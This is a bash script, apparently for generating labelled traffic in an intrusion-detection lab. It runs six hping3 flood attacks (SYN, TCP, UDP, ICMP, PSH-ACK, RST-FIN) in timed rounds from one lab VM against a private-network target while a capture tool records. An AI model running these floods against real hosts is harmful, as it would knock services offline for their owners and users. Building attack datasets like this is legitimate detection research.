#!/bin/bash
# =============================================================================
# dos_topup.sh — Run on VM1 (192.168.1.150)
# DoS attacks — single source IP, limited rate (u500 = 500 microseconds)
#
# Attacks:
#   1. DoS_SYN_Flood       hping3 -S -p 80 -i u1500
#   2. DoS_TCP_Flood       hping3 -p 80 -i u1500
#   3. DoS_UDP_Flood       hping3 --udp -p 80 -i u1500
#   4. DoS_ICMP_Flood      hping3 --icmp -i u1500
#   5. DoS_PSHACK_Flood    hping3 -PA -p 80 -i u1500
#   6. DoS_RSTFIN_Flood    hping3 -RF -p 80 -i u1500
#
# Usage: sudo bash dos_topup.sh
# Extractor mode: sudo python3 network_extractor.py dos
# =============================================================================

TARGET="192.168.1.215"
DURATION=180     # 3 minutes attack
BREAK=60         # 1 minute break between attacks
IFACE="eth0"

RED='\033[0;31m'; GREEN='\033[0;32m'; CYAN='\033[0;36m'; NC='\033[0m'
log()  { echo -e "${GREEN}[+]${NC} $1"; }
info() { echo -e "${CYAN}[*]${NC} $1"; }

echo "============================================"
echo "DoS Topup Script — VM1 (192.168.1.150)"
echo "============================================"
echo "Target:   $TARGET"
echo "Duration: ${DURATION}s per attack ($(( DURATION/60 )) min)"
echo "Rate:     u1500 (667 pps)"
echo "Source:   fixed VM1 IP (single source)"
echo ""
echo "Extractor must be running in DOS mode:"
echo "  sudo python3 network_extractor.py dos"
echo "============================================"
echo ""

# Check hping3
if ! command -v hping3 &>/dev/null; then
    echo "hping3 not found — install: sudo apt install hping3"
    exit 1
fi

run_attack() {
    local name=$1
    local cmd=$2
    info "Starting: $name (${DURATION}s)"
    echo "  Command: $cmd"
    eval "sudo timeout $DURATION $cmd -q 2>/dev/null"
    log "$name done"
    echo ""
    info "Break: ${BREAK}s before next attack..."
    sleep $BREAK
}

# 1. DoS SYN Flood
run_attack "DoS_SYN_Flood" \
    "hping3 -S -p 80 -i u1500 $TARGET"

# 2. DoS TCP Flood
run_attack "DoS_TCP_Flood" \
    "hping3 -p 80 -i u1500 $TARGET"

# 3. DoS UDP Flood
run_attack "DoS_UDP_Flood" \
    "hping3 --udp -p 80 -i u1500 $TARGET"

# 4. DoS ICMP Flood
run_attack "DoS_ICMP_Flood" \
    "hping3 --icmp -i u1500 $TARGET"

# 5. DoS PSH-ACK Flood
run_attack "DoS_PSHACK_Flood" \
    "hping3 -PA -p 80 -i u1500 $TARGET"

# 6. DoS RST-FIN Flood
run_attack "DoS_RSTFIN_Flood" \
    "hping3 -RF -p 80 -i u1500 $TARGET"

echo "============================================"
echo "All DoS attacks complete!"
echo "Total time: $(( (DURATION + BREAK) * 6 / 60 )) minutes"
echo "============================================"
